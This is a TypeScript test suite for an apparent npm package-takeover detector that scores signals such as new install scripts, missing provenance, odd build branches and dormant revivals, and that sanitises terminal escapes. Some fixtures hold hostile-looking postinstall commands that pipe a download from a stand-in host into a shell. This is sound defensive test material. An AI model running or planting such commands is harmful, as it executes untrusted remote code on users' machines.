import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import type { RegistryFacts, VersionFacts } from '../../src/registry/registry.ts';
import { hijackSignals, preview, signalScore } from '../../src/registry/signals.ts';

const NOW = new Date('2026-12-20T12:00:00Z');
const v = (over: Partial<VersionFacts> = {}): VersionFacts => ({
  version: '1.0.0',
  hasInstallScript: false,
  provenance: false,
  ...over,
});
const texts = (f: RegistryFacts) => hijackSignals(f, NOW, 72).map((s) => `${s.text} +${s.points}`);

describe('hijackSignals', () => {
  it('scores the classic takeover pattern and caps it at 100', () => {
    const facts: RegistryFacts = {
      publishedAt: '2026-12-20T09:00:00Z',
      current: v({ version: '1.0.1', hasInstallScript: true, unpackedSize: 720_000 }),
      previous: v({ provenance: true, unpackedSize: 40_000 }),
      newScripts: { postinstall: 'node setup.js' },
    };
    assert.deepEqual(texts(facts), [
      'published 3 h ago +20',
      'new install script: postinstall "node setup.js" +40',
      'no provenance (1.0.0 had it) +30',
      'size x18 (39 KB -> 703 KB) +25',
    ]);
    assert.equal(signalScore(hijackSignals(facts, NOW, 72)), 100);
  });

  it('counts a personal token after CI once, not with missing provenance', () => {
    const facts = { current: v({ version: '1.0.1' }), previous: v(), leftTrustedPublisher: true };
    assert.deepEqual(texts(facts), ['published with a personal token (CI published 1.0.0) +30']);
    assert.deepEqual(texts({ ...facts, previous: v({ provenance: true }) }), ['no provenance (1.0.0 had it) +30']);
  });

  it('flags a new dependency from outside the registry, once', () => {
    const facts = {
      current: v({ version: '1.0.1', dependencies: ['a', 'b', 'x'], remoteDependencies: ['a', 'x'] }),
      previous: v({ dependencies: ['a'], remoteDependencies: ['a'] }),
    };
    assert.deepEqual(texts(facts), [
      'new dependency from git or a URL since 1.0.0: x +40',
      'new dependency since 1.0.0: b +25',
    ]);
    assert.deepEqual(texts({ current: facts.current }), [], 'nothing to compare a first release with');
  });

  it('counts a new package, but not its burst of first releases', () => {
    assert.deepEqual(texts({ current: v(), packageDays: 0, burst: 5 }), ['the package itself is new: first published the same day +15']);
    assert.deepEqual(texts({ current: v(), packageDays: 1 }), ['the package itself is new: first published 1 day earlier +15']);
    assert.deepEqual(texts({ current: v(), packageDays: 30, burst: 5 }), ['5 other versions published within 24 h +15']);
  });

  it('flags a build from an odd branch or by an event outsiders can trigger', () => {
    const built = (ref: string, event = 'push') => ({ repository: 'github.com/a/b', workflow: 'release.yml', ref, event });
    const run = (now: ReturnType<typeof built>, before = built('refs/heads/main'), version = '7.29.1') =>
      texts({
        current: v({ version, provenance: true, provenanceSource: now }),
        previous: v({ version: '7.29.0', provenance: true, provenanceSource: before }),
      });
    assert.deepEqual(run(built('refs/heads/oidc-test')), ['built from branch oidc-test of github.com/a/b (release.yml); 7.29.0 was not +30']);
    assert.deepEqual(run(built('refs/heads/main', 'issue_comment')), [
      'built on issue_comment, which outsiders can trigger, of github.com/a/b (release.yml); 7.29.0 was not +30',
    ]);
    // Maintenance and release branches, tags, and a project that always builds that way.
    for (const ref of ['refs/heads/7.x', 'refs/heads/v2.x', 'refs/heads/sdk-7', 'refs/heads/fix-v7.29.1', 'refs/heads/changeset-release/main', 'refs/tags/v7.29.1']) {
      assert.deepEqual(run(built(ref)), [], ref);
    }
    assert.deepEqual(run(built('refs/heads/spring'), built('refs/heads/winter')), []);
    assert.deepEqual(run(built('refs/heads/main', 'issue_comment'), built('refs/heads/main', 'issue_comment')), []);
    assert.deepEqual(run({ repository: 'github.com/a/b', workflow: 'release.yml' } as ReturnType<typeof built>), [], 'no data');
  });

  it('reports a removed version and nothing else', () => {
    assert.deepEqual(texts({ removed: true }), ['version removed from the npm registry +60']);
  });

  it('is quiet for an ordinary release', () => {
    const facts: RegistryFacts = {
      publishedAt: '2026-12-01T00:00:00Z',
      current: v({ version: '1.0.1', hasInstallScript: true, provenance: true, unpackedSize: 41_000 }),
      previous: v({ hasInstallScript: true, provenance: true, unpackedSize: 40_000 }),
    };
    assert.deepEqual(texts(facts), []);
  });

  it('handles a first release and an implicit build step', () => {
    assert.deepEqual(texts({ current: v({ hasInstallScript: true }), newScripts: {} }), [
      'install script in a first release: an implicit build step (binding.gyp) +40',
    ]);
  });

  it('needs both the ratio and real growth for a size jump', () => {
    const small = { current: v({ unpackedSize: 50_000 }), previous: v({ unpackedSize: 5_000 }) };
    assert.deepEqual(texts(small), [], 'x10 but only +45 KB');
    const big = { current: v({ unpackedSize: 2_000_000 }), previous: v({ unpackedSize: 500_000 }) };
    assert.deepEqual(texts(big), [], '+1.5 MB but only x4');
  });

  it('counts "fresh" only inside the cooldown', () => {
    assert.deepEqual(texts({ publishedAt: '2026-12-17T13:00:00Z' }), ['published 3 days ago +20']);
    assert.deepEqual(texts({ publishedAt: '2026-12-17T11:00:00Z' }), []);
  });
});

describe('takeover signals from dependencies, publisher and provenance', () => {
  it('flags a dependency added in a patch or minor release, and names it', () => {
    const facts: RegistryFacts = {
      current: v({ version: '3.3.6', dependencies: ['flatmap-stream', 'through'] }),
      previous: v({ version: '3.3.5', dependencies: ['through'] }),
    };
    assert.deepEqual(texts(facts), ['new dependency since 3.3.5: flatmap-stream +25']);
  });

  it('lets a breaking release add dependencies', () => {
    const bump = (from: string, to: string) =>
      texts({ current: v({ version: to, dependencies: ['x'] }), previous: v({ version: from }) });
    assert.deepEqual(bump('1.4.0', '2.0.0'), []);
    assert.deepEqual(bump('0.1.0', '0.2.0'), []);
    assert.deepEqual(bump('0.1.0', '0.1.1'), ['new dependency since 0.1.0: x +25']);
    assert.deepEqual(texts({ current: v({ dependencies: ['x'] }) }), [], 'a first release has no previous');
  });

  it('names three new dependencies and counts the rest', () => {
    const facts = { current: v({ version: '1.0.1', dependencies: ['a', 'b', 'c', 'd', 'e'] }), previous: v() };
    assert.deepEqual(texts(facts), ['new dependency since 1.0.0: a, b, c and 2 more +25']);
  });

  it('flags the first release by an npm account', () => {
    const facts = { newPublisher: true, current: v({ version: '1.0.1' }), previous: v() };
    assert.deepEqual(texts(facts), ['first release by this npm account +25']);
  });

  it('flags provenance from another repository or workflow', () => {
    const from = (repository: string, workflow = '.github/workflows/release.yml') => ({ repository, workflow });
    const facts: RegistryFacts = {
      current: v({ version: '1.0.1', provenance: true, provenanceSource: from('github.com/evil/fork') }),
      previous: v({ provenance: true, provenanceSource: from('github.com/acme/lib') }),
    };
    assert.deepEqual(texts(facts), [
      'built from github.com/evil/fork (.github/workflows/release.yml); 1.0.0 came from github.com/acme/lib (.github/workflows/release.yml) +30',
    ]);
    const same = { ...facts, current: v({ version: '1.0.1', provenance: true, provenanceSource: from('github.com/acme/lib') }) };
    assert.deepEqual(texts(same), []);
  });

  it('fails suspect on the event-stream pattern: a new dependency from a new publisher', () => {
    const facts: RegistryFacts = {
      newPublisher: true,
      current: v({ version: '3.3.6', dependencies: ['flatmap-stream'] }),
      previous: v({ version: '3.3.5' }),
    };
    assert.equal(signalScore(hijackSignals(facts, NOW, 72)), 50);
  });
});

describe('revival, burst and risky install scripts', () => {
  it('flags a release after a year without one, and not before', () => {
    assert.deepEqual(texts({ dormantDays: 1100 }), ['first release in 3 years +20']);
    assert.deepEqual(texts({ dormantDays: 400 }), ['first release in 13 months +20']);
    assert.deepEqual(texts({ dormantDays: 365 }), []);
  });

  it('flags two or more other versions within 24 hours', () => {
    assert.deepEqual(texts({ burst: 2 }), ['2 other versions published within 24 h +15']);
    assert.deepEqual(texts({ burst: 1 }), [], 'a backport on the same day is ordinary');
  });

  it('flags a risky install command, new or not, and makes it safe to print', () => {
    const facts: RegistryFacts = {
      current: v({ version: '1.0.1', hasInstallScript: true }),
      previous: v({ hasInstallScript: true }),
      riskyScripts: [{ hook: 'postinstall', command: 'curl -s https://x.example/i.sh | sh\u001b[2J', why: 'pipes a download into a shell' }],
    };
    assert.deepEqual(texts(facts), [
      'install script postinstall "curl -s https://x.example/i.sh | sh [2J" (pipes a download into a shell) +30',
    ]);
  });

  it('shows a risky command the previous version had too, for no points, so a fresh release passes', () => {
    const facts: RegistryFacts = {
      publishedAt: '2026-12-20T10:00:00Z',
      current: v({ version: '1.0.1', hasInstallScript: true }),
      previous: v({ hasInstallScript: true }),
      riskyScripts: [{ hook: 'postinstall', command: 'curl -s https://x.example/i.sh | sh', why: 'pipes a download into a shell', unchanged: '1.0.0' }],
    };
    assert.deepEqual(texts(facts), [
      'published 2 h ago +20',
      'install script postinstall "curl -s https://x.example/i.sh | sh" (pipes a download into a shell, unchanged since 1.0.0) +0',
    ]);
    assert.equal(signalScore(hijackSignals(facts, NOW, 72)), 20);
    const rewritten = { ...facts, riskyScripts: [{ ...facts.riskyScripts?.[0], unchanged: undefined } as NonNullable<RegistryFacts['riskyScripts']>[number]] };
    assert.equal(signalScore(hijackSignals(rewritten, NOW, 72)), 50, 'an existing hook rewritten into a payload still fails');
  });

  it('fails suspect on the coa 2.0.3 pattern: a fresh release after years, with a new install script', () => {
    const facts: RegistryFacts = {
      publishedAt: '2026-12-20T10:00:00Z',
      dormantDays: 1200,
      current: v({ version: '2.0.3', hasInstallScript: true }),
      previous: v({ version: '2.0.2' }),
      newScripts: { preinstall: 'start /b node compile.js' },
    };
    const signals = hijackSignals(facts, NOW, 72);
    assert.deepEqual(signals.map((s) => s.code), ['fresh', 'new-install-script', 'dormant-revived']);
    assert.equal(signalScore(signals), 80);
  });

  it('does not fail suspect on a burst of fresh releases alone', () => {
    assert.equal(signalScore(hijackSignals({ publishedAt: '2026-12-20T10:00:00Z', burst: 3 }, NOW, 72)), 35);
  });
});

describe('preview', () => {
  it('strips terminal escapes and control characters, and shortens', () => {
    assert.equal(preview('\u001b[31mcurl x | sh\u0007\n\tdone'), '[31mcurl x | sh done');
    assert.equal(preview('a'.repeat(100)).length, 60);
  });
});
